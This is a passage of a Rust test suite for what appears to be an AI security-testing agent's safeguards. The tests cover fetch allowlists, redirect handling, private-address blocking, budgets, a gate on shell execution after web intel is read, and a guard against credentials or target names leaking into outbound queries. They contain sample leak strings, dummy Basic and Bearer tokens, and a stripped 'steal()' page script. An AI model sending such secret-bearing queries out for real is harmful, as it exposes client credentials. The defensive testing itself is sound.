    assert_eq!(meta.media_type, WEB_INTEL_FETCH_MEDIA_TYPE);
    assert!(meta.label.starts_with("web_fetch "));
    let raw = broker.store().read_artifact(&hash).unwrap();
    let full = String::from_utf8_lossy(&raw);
    assert!(full.contains("Rotate the signing key") && !full.contains("steal()"));
    assert_eq!(state.web_fetches_used, 1);
    assert!(state.has_ingested_external_intel);
    drop(state);
    assert_eq!(log.request_lines(), vec!["GET /guide HTTP/1.1".to_string()]);
    assert_eq!(
        log.requests.lock().unwrap()[0].1,
        format!("127.0.0.1:{port}")
    );

    // Case-scoped cache: served from memory, still recorded and still counted.
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://nvd.nist.gov/guide", None),
        )
        .await
        .unwrap();
    assert!(res.cached && !res.focused);
    assert_eq!(log.len(), 1);
    assert_eq!(broker.store().read_arc().unwrap().web_fetches_used, 2);

    // Same-host redirect: followed.
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://nvd.nist.gov/old", None),
        )
        .await
        .unwrap();
    assert_eq!(
        (res.status, res.final_url.as_str()),
        (200, "https://nvd.nist.gov/guide")
    );
    assert!(res.cross_host_redirect.is_none());
    assert_eq!(
        log.request_lines()[1..],
        vec![
            "GET /old HTTP/1.1".to_string(),
            "GET /guide HTTP/1.1".to_string()
        ]
    );

    // ---- matrix item 2: cross-host redirect is returned, and grants exactly its location ----
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://nvd.nist.gov/vuln/detail/CVE-2025-1234", None),
        )
        .await
        .unwrap();
    let redirect = res.cross_host_redirect.unwrap();
    assert_eq!(
        (redirect.status, redirect.location.as_str()),
        (302, "https://vendor.example.org/advisory")
    );
    assert!(redirect.location_allowed);
    assert_eq!(
        log.request_lines().last().unwrap(),
        "GET /vuln/detail/CVE-2025-1234 HTTP/1.1"
    );
    let reason = expect_denied(
        &broker,
        intel_fetch("https://vendor.example.org/other", None),
    )
    .await;
    assert!(reason.contains("fetch_allowed_hosts"), "{reason}");
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://vendor.example.org/advisory", None),
        )
        .await
        .unwrap();
    assert_eq!(res.status, 200);
    assert!(res.markdown.contains("Fixed in 2.4.2"));

    // A URL that was itself granted by a redirect never grants another hop, even across a
    // same-host redirect in between.
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://github.com/advisories/GHSA-2222-3333-4444", None),
        )
        .await
        .unwrap();
    assert_eq!(
        res.cross_host_redirect.unwrap().location,
        "https://vendor.example.org/patch"
    );
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://vendor.example.org/patch", None),
        )
        .await
        .unwrap();
    let redirect = res.cross_host_redirect.unwrap();
    assert_eq!(redirect.location, "https://cdn.example.net/patch.diff");
    assert!(!redirect.location_allowed);
    let state = broker.store().read_arc().unwrap();
    assert!(
        !state
            .allowed_intel_fetch_urls
            .contains("https://cdn.example.net/patch.diff")
    );
    assert!(
        state
            .derived_intel_fetch_urls
            .contains("https://vendor.example.org/patch")
    );
    drop(state);
    let reason = expect_denied(
        &broker,
        intel_fetch("https://cdn.example.net/patch.diff", None),
    )
    .await;
    assert!(reason.contains("fetch_allowed_hosts"), "{reason}");

    // Redirects into the target estate or towards a private address grant nothing.
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://github.com/to-target", None),
        )
        .await
        .unwrap();
    let redirect = res.cross_host_redirect.unwrap();
    assert_eq!(redirect.location, "https://app.acme-bank.test/admin");
    assert!(!redirect.location_allowed);
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://github.com/to-private", None),
        )
        .await
        .unwrap();
    assert!(!res.cross_host_redirect.unwrap().location_allowed);
    assert_eq!(
        log.request_lines().last().unwrap(),
        "GET /to-private HTTP/1.1"
    );

    // ---- matrix item 2: address checks (allowlist widened so the transport is reached) ----
    set_policy(
        &broker,
        |policy| {
            policy.web_intel.fetch_allowed_hosts.extend(
                [
                    "192.168.1.5",
                    "intranet.example.org",
                    "mixed.example.org",
                    "nx-holmes-90.invalid",
                ]
                .map(str::to_string),
            );
        },
        "#90 test: widen the fetch allowlist to reach the address checks",
    );
    broker.set_web_intel_test_dns(
        "mixed.example.org",
        vec![
            "93.184.216.34".parse().unwrap(),
            "192.168.1.1".parse().unwrap(),
        ],
    );
    let reason = expect_denied(&broker, intel_fetch("https://192.168.1.5/", None)).await;
    assert!(
        reason.contains("'192.168.1.5' is a non-public address"),
        "{reason}"
    );
    let reason = expect_denied(&broker, intel_fetch("https://intranet.example.org/", None)).await;
    assert!(
        reason.contains("resolved to non-public address 10.0.0.5"),
        "{reason}"
    );
    let reason = expect_denied(&broker, intel_fetch("https://mixed.example.org/", None)).await;
    assert!(
        reason.contains("non-public address 192.168.1.1"),
        "{reason}"
    );
    let reason = expect_denied(&broker, intel_fetch("https://nx-holmes-90.invalid/", None)).await;
    assert!(reason.contains("did not resolve locally"), "{reason}");
    // An in-scope target is diverted to http_request rather than fetched.
    let reason = expect_denied(&broker, intel_fetch("https://10.0.0.7/", None)).await;
    assert!(reason.contains("in-scope target"), "{reason}");

    // ---- budget: ledger-folded, cached pages included ----
    let used = broker.store().read_arc().unwrap().web_fetches_used;
    set_policy(
        &broker,
        |policy| policy.web_intel.max_fetches_per_case = used,
        "#90 test: exhaust the fetch budget",
    );
    let reason = expect_denied(&broker, intel_fetch("https://nvd.nist.gov/guide", None)).await;
    assert!(reason.contains("budget"), "{reason}");
    assert_eq!(broker.store().read_arc().unwrap().web_fetches_used, used);
    set_policy(
        &broker,
        |policy| policy.web_intel.max_fetches_per_case = 48,
        "#90 test: restore the fetch budget",
    );

    // ---- matrix item 7: replaying the ledger restores every counter and permission ----
    let before = broker.store().read_arc().unwrap();
    let snapshot = (
        before.web_searches_used,
        before.web_fetches_used,
        before.allowed_intel_fetch_urls.clone(),
        before.derived_intel_fetch_urls.clone(),
        before
            .executions
            .values()
            .filter(|r| r.intel_usage.is_some())
            .count(),
    );
    assert_eq!(snapshot.4, 9);
    drop(before);
    let reopened_store = CaseStore::new(&case_dir);
    let reopened = reopened_store.read_arc().unwrap();
    assert_eq!(
        (
            reopened.web_searches_used,
            reopened.web_fetches_used,
            reopened.allowed_intel_fetch_urls.clone(),
            reopened.derived_intel_fetch_urls.clone(),
            reopened
                .executions
                .values()
                .filter(|r| r.intel_usage.is_some())
                .count(),
        ),
        snapshot
    );
    assert!(reopened.has_ingested_external_intel);
    drop(reopened);
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let second = RuntimeBroker::new(reopened_store, ApprovalHub::new(), tx)
        .unwrap()
        .with_approval_timeout(Duration::from_secs(10));
    second.set_web_intel_test_endpoint("vendor.example.org", &standin);
    let res = second
        .web_fetch(
            ActorRole::Worker,
            "worker-2",
            intel_fetch("https://vendor.example.org/advisory", None),
        )
        .await
        .unwrap();
    assert_eq!(res.status, 200);
    assert!(!res.cached, "the page cache is per process");
    let reason = expect_denied(
        &second,
        intel_fetch("https://vendor.example.org/other", None),
    )
    .await;
    assert!(reason.contains("fetch_allowed_hosts"), "{reason}");

    // ---- matrix item 1: write fallback and host-side execution gate after ingestion ----
    let mut rx = broker.subscribe();
    let broker_bg = broker.clone();
    let after_intel = mutating_post(&target_origin, "after=1");
    let paused = tokio::spawn(async move {
        broker_bg
            .http_request(ActorRole::Worker, "worker-1", after_intel)
            .await
    });
    let pending = loop {
        match rx.recv().await.unwrap() {
            RuntimeEvent::ApprovalPending { request, .. } => break request,
            _ => continue,
        }
    };
    let rev = broker.store().read_arc().unwrap().revision;
    broker
        .resolve_approval(
            rev,
            &pending.id,
            ApprovalDecision::ApprovedOnce,
            Some("#90 test".into()),
        )
        .unwrap();
    assert_eq!(paused.await.unwrap().unwrap().status, 200);

    let err = broker
        .exec_shell(ActorRole::Worker, "worker-1", gate_echo())
        .await
        .unwrap_err();
    assert!(
        matches!(&err, RuntimeError::Denied(reason) if reason.contains("allow_local_exec_after_intel")),
        "{err:?}"
    );
    // The same holds for a script the model wrote itself after ingesting intel: the gate
    // keys on the ledger state, not on artifact references.
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "tools/harmless.sh",
            b"#!/bin/sh\necho written-after-intel\n",
        )
        .unwrap();
    let written_script = ShellExecRequest {
        args: vec!["tools/harmless.sh".into()],
        ..gate_echo()
    };
    let err = broker
        .exec_shell(ActorRole::Worker, "worker-1", written_script.clone())
        .await
        .unwrap_err();
    assert!(
        matches!(&err, RuntimeError::Denied(reason) if reason.contains("allow_local_exec_after_intel")),
        "{err:?}"
    );
    let err = broker
        .crystallize_tool(
            ActorRole::Worker,
            "worker-1",
            "tool-90",
            "poc-90",
            "runs the downloaded PoC",
            None,
            "tools/poc-90.sh",
            b"#!/bin/sh\necho poc\n",
            "poc-90",
        )
        .unwrap_err();
    assert!(
        matches!(&err, RuntimeError::Denied(reason) if reason.contains("allow_local_exec_after_intel"))
    );
    let state = broker.store().read_arc().unwrap();
    for tool in ["shell_exec", "crystallize_tool"] {
        assert!(
            state.executions.values().any(|r| r.tool == tool
                && r.status == ExecutionStatus::Denied
                && r.actor == ActorRole::Worker
                && r.error
                    .as_deref()
                    .is_some_and(|e| e.contains("allow_local_exec_after_intel"))),
            "no Denied ledger entry for {tool}"
        );
    }
    assert!(!state.crystallized_tools.contains_key("tool-90"));
    assert_eq!(
        state.evaluate_risk(RiskActionClass::CredentialUse, None),
        RiskTier::Approve
    );
    assert_eq!(
        state.evaluate_risk(RiskActionClass::NetworkRead, None),
        RiskTier::Auto
    );
    drop(state);
    // `VerificationSpec::CommandPoC` reaches the host through the same gate: the Verifier
    // gets a not-executed receipt, and nothing is run (so nothing is judged) on that basis.
    let measured = broker
        .store()
        .read_arc()
        .unwrap()
        .target_measured_artifacts
        .iter()
        .next()
        .expect("an in-scope request was measured earlier")
        .clone();
    broker
        .store()
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-90-command-poc".into(),
                title: "Command PoC after intel ingestion".into(),
                class: FindingClass::BrokenAccessControl,
                severity_candidate: SeverityCandidate::High,
                cwe: None,
                target: target_origin.clone(),
                summary: "s".into(),
                impact: "i".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [measured].into(),
                verification: VerificationSpec::CommandPoC {
                    command: "sh".into(),
                    args: vec!["-c".into(), "echo GATE-90-RAN".into()],
                    cwd: None,
                    expect_exit_code: Some(0),
                    expect_stdout_contains: Some("GATE-90-RAN".into()),
                    expect_stderr_contains: None,
                    script_artifact_hash: None,
                    timeout_secs: 5,
                },
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
                claim_kind: None,
                attempt_id: None,
                claim: None,
            },
        )
        .unwrap();
    let receipt = broker
        .run_verification("verifier-90", None, "f-90-command-poc")
        .await
        .unwrap();
    assert_eq!(receipt.outcome, VerificationOutcome::Inconclusive);
    assert!(
        receipt.summary.contains("PoC was not executed")
            && receipt.summary.contains("allow_local_exec_after_intel"),
        "{}",
        receipt.summary
    );
    let report: serde_json::Value = serde_json::from_slice(
        &broker
            .store()
            .read_artifact(receipt.artifact_hashes.first().unwrap())
            .unwrap(),
    )
    .unwrap();
    assert_eq!(
        report.pointer("/kind"),
        Some(&serde_json::json!("command_poc"))
    );
    assert_eq!(
        report.pointer("/status"),
        Some(&serde_json::json!("inconclusive_not_executed"))
    );
    assert!(
        report
            .pointer("/reason")
            .and_then(serde_json::Value::as_str)
            .is_some_and(|r| r.contains("allow_local_exec_after_intel")),
        "{report}"
    );
    assert!(
        broker
            .store()
            .read_arc()
            .unwrap()
            .executions
            .values()
            .any(|r| r.tool == "shell_exec"
                && r.actor == ActorRole::Verifier
                && r.status == ExecutionStatus::Denied),
        "no Denied ledger entry for the Verifier's CommandPoC"
    );
    // The Operator is never locked out of the machine.
    broker
        .exec_shell(ActorRole::Operator, "operator", gate_echo())
        .await
        .unwrap();

    // Explicit risk acceptance: the gate opens, writes stay on Auto.
    set_policy(
        &broker,
        |policy| {
            policy.web_intel.allow_local_exec_after_intel = true;
            policy.web_intel.allow_auto_write_after_intel = true;
        },
        "#90 test: accept the risk",
    );
    broker
        .exec_shell(ActorRole::Worker, "worker-1", gate_echo())
        .await
        .unwrap();
    let run = broker
        .exec_shell(ActorRole::Worker, "worker-1", written_script)
        .await
        .unwrap();
    assert!(
        run.stdout_preview.contains("written-after-intel"),
        "the script itself is harmless: {}",
        run.stdout_preview
    );
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            mutating_post(&target_origin, "accepted=1"),
        )
        .await
        .unwrap();
    while let Ok(event) = rx.try_recv() {
        assert!(!matches!(event, RuntimeEvent::ApprovalPending { .. }));
    }

    // An offline Docker sandbox is not a host-side execution path.
    set_policy(
        &broker,
        |policy| {
            policy.web_intel.allow_local_exec_after_intel = false;
            policy.sandbox = SandboxMode::Docker {
                image: "alpine:3.20".into(),
                network_enabled: false,
            };
        },
        "#90 test: offline docker",
    );
    let state = broker.store().read_arc().unwrap();
    assert_eq!(
        broker.web_intel_exec_gate_reason(&state, ActorRole::Worker),
        None
    );
    drop(state);
    set_policy(
        &broker,
        |policy| {
            policy.sandbox = SandboxMode::Docker {
                image: "alpine:3.20".into(),
                network_enabled: true,
            };
        },
        "#90 test: docker with networking",
    );
    let state = broker.store().read_arc().unwrap();
    assert!(
        broker
            .web_intel_exec_gate_reason(&state, ActorRole::Worker)
            .is_some()
    );
    assert!(
        broker
            .web_intel_exec_gate_reason(&state, ActorRole::Verifier)
            .is_some()
    );
    assert_eq!(
        broker.web_intel_exec_gate_reason(&state, ActorRole::Operator),
        None
    );

    target_task.abort();
}

/// Matrix items 5 and 7 on the key-free channel: routes, merged advisories, ledger record,
/// guard over every argument, and `evidence_artifact_hash` as local bookkeeping only.
#[tokio::test]
async fn issue_90_free_key_channel_queries_osv_github_and_nvd() {
    let temp = tempfile::tempdir().unwrap();
    let (port, log) = spawn_intel_standin(vec![
        StandinRoute {
            path: "/v1/query",
            status: 200,
            content_type: "application/json",
            body: r#"{"vulns":[{"id":"PYSEC-2025-0001","aliases":["CVE-2025-1111","GHSA-aaaa-bbbb-cccc"],"summary":"Path traversal in demo-pkg","affected":[{"ranges":[{"events":[{"introduced":"0"},{"fixed":"1.2.3"}]}]}],"references":[{"url":"https://osv.dev/vulnerability/PYSEC-2025-0001"}]}]}"#,
            location: None,
        },
        StandinRoute {
            path: "/advisories",
            status: 200,
            content_type: "application/json",
            body: r#"[{"ghsa_id":"GHSA-aaaa-bbbb-cccc","identifiers":["GHSA-aaaa-bbbb-cccc","CVE-2025-1111"],"summary":"Path traversal in demo-pkg","severity":"moderate","vulnerabilities":[{"first_patched_version":{"identifier":"1.2.3"}}],"references":[{"url":"https://github.com/advisories/GHSA-aaaa-bbbb-cccc"}],"published_at":"2025-01-01T00:00:00Z"}]"#,
            location: None,
        },
        StandinRoute {
            path: "/rest/json/cves/2.0",
            status: 200,
            content_type: "application/json",
            body: r#"{"vulnerabilities":[{"cve":{"id":"CVE-2025-1111","descriptions":[{"lang":"en","value":"Demo description"}],"metrics":{"cvssMetricV31":[{"cvssData":{"baseSeverity":"HIGH"}}]},"references":[{"url":"https://nvd.nist.gov/vuln/detail/CVE-2025-1111"}],"configurations":[{"nodes":[{"cpeMatch":[{"criteria":"cpe:2.3:a:demo:demo-pkg:*:*:*:*:*:*:*:*"}]}]}],"cisaExploitAdd":"2025-02-01"}}]}"#,
            location: None,
        },
    ])
    .await;
    let standin = format!("http://127.0.0.1:{port}");
    let broker = setup_broker(
        &temp.path().join("case"),
        vec![TargetSpec::WebOrigin {
            origin: "https://app.acme-bank.test".into(),
            notes: None,
        }],
        intel_policy(),
    );
    for host in ["api.osv.dev", "api.github.com", "services.nvd.nist.gov"] {
        broker.set_web_intel_test_endpoint(host, &standin);
    }
    let keyword = || StructuredIntelQuery {
        query: "spring framework auth bypass".into(),
        ..Default::default()
    };
    let package = || StructuredIntelQuery {
        query: "demo-pkg 1.2.2 path traversal".into(),
        ecosystem: Some("pip".into()),
        package: Some("demo-pkg".into()),
        version: Some("1.2.2".into()),
        cve_id: None,
    };
    let cve = || StructuredIntelQuery {
        query: "what is CVE-2025-1111".into(),
        ..Default::default()
    };

    // Routing: a CVE id anywhere in the query, a complete package coordinate, else keywords.
    assert_eq!(keyword().route(), IntelRoute::Keyword);
    assert_eq!(package().route(), IntelRoute::Package);
    assert_eq!(cve().route(), IntelRoute::Cve);
    assert_eq!(
        StructuredIntelQuery {
            query: "demo-pkg".into(),
            ecosystem: Some("pip".into()),
            package: Some("demo-pkg".into()),
            version: None,
            cve_id: None,
        }
        .route(),
        IntelRoute::Keyword
    );

    // Guard first: the target name never leaves the host, nothing is sent.
    let err = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &StructuredIntelQuery {
                query: "acme-bank.test login bypass".into(),
                ..Default::default()
            },
            None,
            None,
        )
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("target domain")),
        "{err:?}"
    );
    let err = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &StructuredIntelQuery {
                query: "path traversal".into(),
                package: Some("app.acme-bank.test".into()),
                ..Default::default()
            },
            None,
            None,
        )
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("`package`")),
        "{err:?}"
    );
    assert_eq!(log.len(), 0);

    // Package coordinate: OSV by POST, GitHub Advisories by `affects` + `ecosystem`.
    let out = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &package(),
            Some("intent-1"),
            None,
        )
        .await
        .unwrap();
    assert_eq!(out["mode"], "structured_free_key");
    assert_eq!(out["route"], "Package");
    let requests = log.requests.lock().unwrap().clone();
    assert_eq!(requests.len(), 2);
    assert_eq!(requests[0].0, "POST /v1/query HTTP/1.1");
    assert_eq!(
        serde_json::from_str::<serde_json::Value>(&requests[0].2).unwrap(),
        serde_json::json!({"package": {"name": "demo-pkg", "ecosystem": "PyPI"}, "version": "1.2.2"})
    );
    assert_eq!(
        requests[1].0,
        "GET /advisories?affects=demo-pkg%401.2.2&ecosystem=pip HTTP/1.1"
    );
    let github_head = log.heads.lock().unwrap()[1].to_ascii_lowercase();
    assert!(
        github_head.contains("x-github-api-version: 2022-11-28"),
        "{github_head}"
    );
    assert!(
        github_head.contains("accept: application/vnd.github+json"),
        "{github_head}"
    );
    let advisories = out["advisories"].as_array().unwrap();
    assert_eq!(advisories.len(), 1);
    assert_eq!(advisories[0]["key"], "CVE-2025-1111");
    assert_eq!(
        advisories[0]["sources"],
        serde_json::json!(["osv", "github"])
    );
    assert_eq!(
        advisories[0]["fixed_versions"],
        serde_json::json!(["1.2.3"])
    );
    assert_eq!(advisories[0]["severity"], "moderate");
    let state = broker.store().read_arc().unwrap();
    assert_eq!(state.web_searches_used, 1);
    assert_eq!(state.web_fetches_used, 0);
    let record = state
        .executions
        .values()
        .find(|r| r.tool == WEB_SEARCH_TOOL && r.status == ExecutionStatus::Succeeded)
        .unwrap();
    assert_eq!(record.intent_id.as_deref(), Some("intent-1"));
    assert_eq!(record.intel_usage.as_ref().unwrap().search_calls, 2);
    let hash = out["artifact_hash"].as_str().unwrap();
    assert!(record.artifact_hashes.contains(hash));
    assert_eq!(
        state.artifacts[hash].media_type,
        WEB_INTEL_SEARCH_MEDIA_TYPE
    );
    drop(state);

    // CVE id taken from the query: NVD `cveIds` and GitHub `cve_id`; records merge by CVE.
    log.clear();
    let out = broker
        .web_intel_free_key_search(ActorRole::Worker, "worker-1", &cve(), None, None)
        .await
        .unwrap();
    assert_eq!(out["route"], "Cve");
    assert_eq!(
        log.request_lines(),
        vec![
            "GET /rest/json/cves/2.0?cveIds=CVE-2025-1111 HTTP/1.1".to_string(),
            "GET /advisories?cve_id=CVE-2025-1111 HTTP/1.1".to_string(),
        ]
    );
    let advisories = out["advisories"].as_array().unwrap();
    assert_eq!(advisories.len(), 1);
    assert_eq!(advisories[0]["key"], "CVE-2025-1111");
    assert_eq!(
        advisories[0]["sources"],
        serde_json::json!(["nvd", "github"])
    );
    assert_eq!(
        advisories[0]["ids"],
        serde_json::json!(["CVE-2025-1111", "GHSA-aaaa-bbbb-cccc"])
    );
    assert_eq!(advisories[0]["severity"], "HIGH");
    assert_eq!(advisories[0]["known_exploited"], true);
    assert_eq!(
        advisories[0]["fixed_versions"],
        serde_json::json!(["1.2.3"])
    );
    assert_eq!(advisories[0]["references"].as_array().unwrap().len(), 2);
    assert_eq!(
        advisories[0]["cpes"],
        serde_json::json!(["cpe:2.3:a:demo:demo-pkg:*:*:*:*:*:*:*:*"])
    );

    // `evidence_artifact_hash` is bookkeeping: linked on the ledger, absent from the wire.
    log.clear();
    let evidence = broker
        .store()
        .store_artifact(
            ActorRole::Runtime,
            "http_request",
            "application/json",
            "GET https://app.acme-bank.test/api/config",
            br#"{"version":"2.4.1","internal_note":"acme-bank.test prod"}"#,
        )
        .unwrap();
    let out = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &cve(),
            Some("intent-2"),
            Some(&evidence.hash),
        )
        .await
        .unwrap();
    assert_eq!(
        log.request_lines(),
        vec![
            "GET /rest/json/cves/2.0?cveIds=CVE-2025-1111 HTTP/1.1".to_string(),
            "GET /advisories?cve_id=CVE-2025-1111 HTTP/1.1".to_string(),
        ]
    );
    let state = broker.store().read_arc().unwrap();
    let record = state
        .executions
        .values()
        .find(|r| r.intent_id.as_deref() == Some("intent-2"))
        .unwrap();
    assert_eq!(record.artifact_hashes.len(), 2);
    assert!(record.artifact_hashes.contains(&evidence.hash));
    let sent = broker
        .store()
        .read_artifact(out["artifact_hash"].as_str().unwrap())
        .unwrap();
    assert!(!String::from_utf8_lossy(&sent).contains("internal_note"));
    let err = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &cve(),
            None,
            Some(&"0".repeat(64)),
        )
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("does not belong to this Case")),
        "{err:?}"
    );
    drop(state);

    // A failing source is reported, and does not fail the call.
    log.clear();
    broker.set_web_intel_test_endpoint("services.nvd.nist.gov", "http://127.0.0.1:9");
    let out = broker
        .web_intel_free_key_search(ActorRole::Worker, "worker-1", &keyword(), None, None)
        .await
        .unwrap();
    assert_eq!(out["route"], "Keyword");
    assert_eq!(out["advisories"], serde_json::json!([]));
    let sources = out["sources"].as_array().unwrap();
    assert_eq!(sources.len(), 1);
    assert_eq!(sources[0]["source"], "nvd");
    assert_eq!(sources[0]["status"], "error");

    // The search budget is ledger-folded as well (a call with a failing source still counts:
    // its sources were queried).
    let state = broker.store().read_arc().unwrap();
    assert_eq!(state.web_searches_used, 4);
    let revision = state.revision;
    let mut policy = state.policy.clone();
    policy.web_intel.max_searches_per_case = 4;
    broker
        .store()
        .update_policy(revision, policy, "#90 test: exhaust the search budget")
        .unwrap();
    drop(state);
    let err = broker
        .web_intel_free_key_search(ActorRole::Worker, "worker-1", &keyword(), None, None)
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("web_search budget")),
        "{err:?}"
    );

    // Opt-in: closed by default.
    let closed = setup_broker(
        &temp.path().join("closed"),
        vec![TargetSpec::Cidr {
            cidr: "192.0.2.0/24".into(),
            notes: None,
        }],
        BoundaryPolicy::default(),
    );
    let err = closed
        .web_intel_free_key_search(ActorRole::Worker, "worker-1", &keyword(), None, None)
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("disabled by Case policy")),
        "{err:?}"
    );
    let err = closed
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://github.com/a", None),
        )
        .await
        .unwrap_err();
    assert!(
        matches!(err, RuntimeError::Denied(ref r) if r.contains("disabled by Case policy")),
        "{err:?}"
    );
}

#[tokio::test]
async fn issue_90_review_fixes_padded_credentials_github_rest_schema_and_concurrent_budget() {
    let temp = tempfile::tempdir().unwrap();

    // 1. Padded `Basic` / `Bearer` secrets containing `=` and double-percent-encoded names/secrets
    //    must be caught by `IntelGuard`.
    let broker = setup_broker(
        &temp.path().join("cred-guard"),
        vec![
            TargetSpec::WebOrigin {
                origin: "https://app.acme-bank.test".into(),
                notes: None,
            },
            TargetSpec::Organization {
                id: "org-nw".into(),
                name: "Northwind Traders".into(),
                aliases: Vec::new(),
                icp_or_asn: None,
                notes: None,
            },
        ],
        intel_policy(),
    );
    std::fs::write(
        broker.store().workspace_dir().join("auth_profiles.json"),
        serde_json::to_vec(&serde_json::json!([
            {
                "id": "basic-1",
                "header_name": "Authorization",
                "header_value": "Basic dXNlcjpzZWNyZXQ="
            },
            {
                "id": "bearer-1",
                "header_name": "Authorization",
                "header_value": "Bearer eyJhbGciOiJIUzI1NiJ9.cGF5bG9hZA=="
            }
        ]))
        .unwrap(),
    )
    .unwrap();
    let state = broker.store().read_arc().unwrap();
    let guard = broker.intel_guard(&state);
    for (label, leaked) in [
        ("full basic b64", "cve lookup dXNlcjpzZWNyZXQ="),
        ("unpadded basic b64", "cve lookup dXNlcjpzZWNyZXQ"),
        ("full bearer b64", "token eyJhbGciOiJIUzI1NiJ9.cGF5bG9hZA=="),
        ("double-encoded basic", "dXNlcjpzZWNyZXQ%253D"),
        ("double-encoded org", "Northwind%2520Traders advisory"),
    ] {
        assert!(
            guard.violation("query", leaked).is_some(),
            "expected IntelGuard violation for {label}: {leaked}"
        );
    }

    // 2. Real GitHub Global Advisories REST schema (`cve_id`, object `identifiers`, string
    //    `first_patched_version`, `html_url`) merges cleanly under `CVE-*` with fixed versions.
    let (port, _log) = spawn_intel_standin(vec![
        StandinRoute {
            path: "/v1/query",
            status: 200,
            content_type: "application/json",
            body: r#"{"vulns":[{"id":"GHSA-9999-8888-7777","aliases":["CVE-2025-9999"],"summary":"OSV summary","affected":[]}]}"#,
            location: None,
        },
        StandinRoute {
            path: "/advisories",
            status: 200,
            content_type: "application/json",
            body: r#"[{"ghsa_id":"GHSA-9999-8888-7777","cve_id":"CVE-2025-9999","html_url":"https://github.com/advisories/GHSA-9999-8888-7777","identifiers":[{"type":"GHSA","value":"GHSA-9999-8888-7777"},{"type":"CVE","value":"CVE-2025-9999"}],"summary":"GitHub summary","severity":"high","vulnerabilities":[{"package":{"ecosystem":"npm","name":"demo-pkg"},"first_patched_version":"2.0.1"}],"references":["https://example.org/advisory"],"published_at":"2025-03-01T00:00:00Z"}]"#,
            location: None,
        },
    ])
    .await;
    let standin = format!("http://127.0.0.1:{port}");
    for host in ["api.osv.dev", "api.github.com"] {
        broker.set_web_intel_test_endpoint(host, &standin);
    }
    let merged = broker
        .web_intel_free_key_search(
            ActorRole::Worker,
            "worker-1",
            &StructuredIntelQuery {
                query: "demo-pkg".into(),
                ecosystem: Some("npm".into()),
                package: Some("demo-pkg".into()),
                version: Some("2.0.0".into()),
                cve_id: None,
            },
            None,
            None,
        )
        .await
        .unwrap();
    let advisories = merged["advisories"].as_array().unwrap();
    assert_eq!(
        advisories.len(),
        1,
        "OSV and GitHub REST must merge on CVE-2025-9999: {merged}"
    );
    assert_eq!(advisories[0]["key"], "CVE-2025-9999");
    assert_eq!(
        advisories[0]["fixed_versions"],
        serde_json::json!(["2.0.1"])
    );
    assert!(
        advisories[0]["references"]
            .as_array()
            .unwrap()
            .iter()
            .any(|u| u.as_str() == Some("https://github.com/advisories/GHSA-9999-8888-7777")),
        "{merged}"
    );

    // 3. Concurrent Swarm TOCTOU budget gate: 4 parallel tasks against `max_searches_per_case = 1`
    //    and `max_fetches_per_case = 1` while network I/O is slow must admit strictly 1 each.
    let slow_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let slow_addr = slow_listener.local_addr().unwrap();
    let slow_hits = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let slow_hits_srv = std::sync::Arc::clone(&slow_hits);
    let slow_srv = tokio::spawn(async move {
        while let Ok((mut stream, _)) = slow_listener.accept().await {
            let hits = std::sync::Arc::clone(&slow_hits_srv);
            tokio::spawn(async move {
                use tokio::io::{AsyncReadExt, AsyncWriteExt};
                let mut buf = [0u8; 2048];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let req_str = String::from_utf8_lossy(&buf[..n]);
                hits.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                tokio::time::sleep(Duration::from_millis(120)).await;
                let (ct, body) = if req_str.contains("/rest/json/cves/2.0") {
                    ("application/json", r#"{"vulnerabilities":[]}"#)
                } else {
                    ("text/markdown", "# Advisory\n\nSafe text.")
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: {ct}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    let mut tight_policy = intel_policy();
    tight_policy.web_intel.max_searches_per_case = 1;
    tight_policy.web_intel.max_fetches_per_case = 1;
    let race_broker = setup_broker(
        &temp.path().join("budget-race"),
        vec![TargetSpec::WebOrigin {
            origin: "https://app.acme-bank.test".into(),
            notes: None,
        }],
        tight_policy,
    );
    let slow_base = format!("http://{slow_addr}");
    for host in ["services.nvd.nist.gov", "github.com"] {
